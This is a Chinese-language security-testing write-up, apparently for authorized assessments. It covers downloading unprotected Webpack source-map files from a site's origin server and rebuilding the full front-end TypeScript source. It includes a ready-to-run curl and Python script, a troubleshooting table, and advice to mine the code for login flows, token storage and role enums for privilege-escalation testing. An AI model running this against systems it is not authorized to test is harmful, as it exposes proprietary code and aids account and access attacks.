# Webpack/CRA SourceMap 未授权下载 → 前端 TS 源码全量还原

## 0. 一句话
`/static/js/main.<hash>.js` 旁边躺着同名的 `.js.map`，nginx 不鉴权、`sourcesContent` 全量内嵌，
下载后离线 3 行 Python 就得到整份前端源码，无需任何凭据。

## 1. 前置条件
- 能直连真实源站 IP（不经 CDN/Cloudflare），Host 头保持业务域名。
- 源站证书 CN 常与业务域名不一致 → 必须 `-k` 或 `--resolve`。
- 本机若有 HTTP 代理 → 必须 `--noproxy '*'`。
- 无需 token / Cookie。仅只读，零副作用。

## 2. 步骤
```bash
IP=$1; HOST=$2; OUT=${3:-out}; mkdir -p "$OUT"
C="curl -sk --noproxy '*' -m 60 -H Host:\ $HOST"

# 2.1 从首页取主包哈希（不要硬编码文件名）
$C "https://$IP/" -o "$OUT/index.html" -w 'index %{http_code} %{size_download}\n'
MAIN=$(grep -oE '/static/js/main\.[a-f0-9]+\.js' "$OUT/index.html" | head -1)
[ -z "$MAIN" ] && { echo "no main bundle"; exit 1; }

# 2.2 同目录对照：父级 manifest 是否 401、LICENSE.txt 是否 200（判断白名单形态）
$C "https://$IP/asset-manifest.json" -o /dev/null -w 'manifest %{http_code} %{size_download}\n'
LIC="${MAIN%.js}.LICENSE.txt"
$C "https://$IP$LIC" -o /dev/null -w 'license  %{http_code} %{size_download}\n'

# 2.3 拉 map
$C "https://$IP$MAIN.map" -o "$OUT/main.js.map" -w 'map %{http_code} %{size_download} ct=%{content_type}\n'
head -c 60 "$OUT/main.js.map"; echo

# 2.4 解析 + 计数（判据核心）
python3 - "$OUT/main.js.map" <<'PY'
import json,sys
m=json.load(open(sys.argv[1]))
print("sources=%d sourcesContent=%d" % (len(m["sources"]), len(m.get("sourcesContent") or [])))
PY

# 2.5 只落业务源码（node_modules 剔掉）
python3 - "$OUT/main.js.map" "$OUT/src" <<'PY'
import json,sys,os
m=json.load(open(sys.argv[1])); os.makedirs(sys.argv[2],exist_ok=True)
n=0
for s,c in zip(m["sources"], m["sourcesContent"]):
    if "node_modules" in s or c is None: continue
    open(os.path.join(sys.argv[2], s.replace("/","__")),"w").write(c); n+=1
print("extracted", n)
PY

# 2.6 直接冲认证链 / 存储 key / 角色枚举
grep -rn --include='*.ts*' -E 'signIn|signInWithEmailAndPassword|Bearer |accessToken|refreshToken|jwtDecode|enum .*Role' "$OUT/src" | head -40
```

## 3. 判据（三档，缺一不判成立）
1. 首页 200，且能从 HTML 取到带内容哈希的 main bundle 名。
2. `.js.map` 返回 200，`Content-Type` 不是 `text/html`（不是 SPA 兜底页），体积与主包同数量级；body 以 `{"version":3,` 起头。
3. `sourcesContent` 条数 == `sources` 条数 → 源码真内嵌，可离线还原。
- 有对照更硬：相邻 `/asset-manifest.json` 回 401/0B、`*.js.LICENSE.txt` 回 200 同目录 → 说明是静态白名单疏漏/构建残留，而非整站公开。

## 4. 拿到源码后优先看什么
- 认证：`signInWithEmailAndPassword` / 登录页 → 认证后端是 Firebase 还是自研、是否二次校验。
- 存储：`accessToken` / `refreshToken` 的 localStorage key、是否 httpOnly、刷新逻辑。
- 网络层：`Authorization: Bearer ${token}` 拼装点、baseURL、拦截器里的重定向与角色判断。
- 角色枚举（本例 `USER=0 / SECURITY=1 / MANAGER=2 / ADMIN=3`）→ 直接喂给越权测试。
- 路由表与服务层 → 全量 API 清单（可配合 webpack chunk 收割继续扩面）。

## 5. 失败排查表
| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 502 / 返回 HTML 外壳 | 仍在走代理打到边缘 | 加 `--noproxy '*'`，`--resolve HOST:443:IP` |
| 401 + 0 字节 | Host 头错，命中默认 vhost | 用业务域名做 Host，先只用 `GET /` 探 |
| map 404、主包正常 | 构建关了 devtool / 发布时删了 map | 换构建版本，或找 `*.js.map` 的其它命名 |
| map 200 但 JSON 解析失败 | 拿到的是 HTML 兜底或分块中断 | 看 content-type 与文件头，`-m` 放宽后重试 |
| sources 有、sourcesContent 为 null | production 只留映射不留源码 | 仍有行号栈可对照，价值下降但仍可用 |

## 6. 边界
- 全部只读；大文件下注意 `-m` 与磁盘（本例单文件 39.6MB）。
- 源码里的 Firebase key / 第三方 key 通常是公开型；真凭据按入交付规范脱敏。
- 打包后 hash 随发布变化，脚本每次从首页现取。